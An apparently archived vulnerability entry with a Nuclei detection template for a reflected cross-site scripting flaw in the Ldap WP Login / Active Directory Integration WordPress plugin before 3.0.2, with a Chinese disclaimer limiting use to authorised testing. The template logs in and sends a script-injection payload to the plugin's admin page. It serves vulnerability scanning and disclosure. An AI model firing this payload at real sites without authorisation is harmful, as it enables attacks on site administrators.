---
title: 'ldap-wp-login-xss: Ldap WP Login / Active Directory Integration < 3.0.2 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Ldap WP Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/ldap-wp-login-xss.yaml
biupoc_url: https://poc.biu.life/ti/8bIigrt6aAWipbRHp83ImcFsw5gLW9a-ll80UfFi-Y61mDWiP2yUozurARYDowvaTkUzlXgr_-t68sdmMIA8YsT_Og0I73BWn5qYDipyO3kuE5UF44a514-nHrVtRTfeuf1E7Y186KGZOv9M60pCdA
references:
- https://wpscan.com/vulnerability/0d9638b9-bf8a-474f-992d-2618884d3f67/
- https://wpscan.com/vulnerability/1dc2cec8-e3dd-414b-8ccb-d73d51b051ee/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/ldap-login-for-intranet-sites/active-directory-integration-ldap-integration-3694-reflected-cross-site-scripting
- https://cve.imfht.com/product/Ldap%20WP%20Login%20/%20Active%20Directory%20Integration?lang=en
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-active-directory-integration-ldap-integration-cross-site-scripting-3-6-94/
- https://wp-safety.org/vulnerabilities/active-directory-integration-ldap-integration-reflected-cross-site-scripting
- https://solidwp.com/blog/wordpress-vulnerability-report-september-7-2022/
---

# ldap-wp-login-xss: Ldap WP Login / Active Directory Integration < 3.0.2 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8bIigrt6aAWipbRHp83ImcFsw5gLW9a-ll80UfFi-Y61mDWiP2yUozurARYDowvaTkUzlXgr_-t68sdmMIA8YsT_Og0I73BWn5qYDipyO3kuE5UF44a514-nHrVtRTfeuf1E7Y186KGZOv9M60pCdA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Ldap WP Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The plugin does not escape generated URLs before outputing them in attrubutes, leading to Reflected Cross-Site Scripting

## PoC

```yaml
id: ldap-wp-login-xss

info:
  name: Ldap WP Login / Active Directory Integration < 3.0.2 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The plugin does not escape generated URLs before outputing them in attrubutes, leading to Reflected Cross-Site Scripting
  remediation: Fixed in version 3.0.2
  reference:
    - https://wpscan.com/vulnerability/1dc2cec8-e3dd-414b-8ccb-d73d51b051ee
  classification:
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 2
  tags: xss,wp-plugin,wordpress,wp,ldap-wp-login-integration-with-active-directory,wpscan,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In
      - |
        GET /wp-admin/admin.php?page=LDAP+authentication+intergrating+with+AD&a"><script>alert(document.domain)</script> HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code_2 == 200'
          - 'contains(header_2, "text/html")'
          - 'contains_all(body_2, "<script>alert(document_domain)</script>", "LDAP-authentication-intergrating-with-AD")'
        condition: and
# digest: 4a0a0047304502200106af73fe0ea56491d59119095dd9497626b495f879ca42cb08bd6efcecb1e802210099bab4672eb4d2858bcef9219e82b48673585681038822f5f82505876f36bbe3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ldap-wp-login-xss-ldap-wp-login-active-directory-integration-3-0-2-cross-site-scripting.yaml`](../../pocs/2025/2025_ldap-wp-login-xss-ldap-wp-login-active-directory-integration-3-0-2-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/ldap-wp-login-xss.yaml
- https://wpscan.com/vulnerability/0d9638b9-bf8a-474f-992d-2618884d3f67/
- https://wpscan.com/vulnerability/1dc2cec8-e3dd-414b-8ccb-d73d51b051ee/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/ldap-login-for-intranet-sites/active-directory-integration-ldap-integration-3694-reflected-cross-site-scripting
- https://cve.imfht.com/product/Ldap%20WP%20Login%20/%20Active%20Directory%20Integration?lang=en
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-active-directory-integration-ldap-integration-cross-site-scripting-3-6-94/
- https://wp-safety.org/vulnerabilities/active-directory-integration-ldap-integration-reflected-cross-site-scripting
- https://solidwp.com/blog/wordpress-vulnerability-report-september-7-2022/
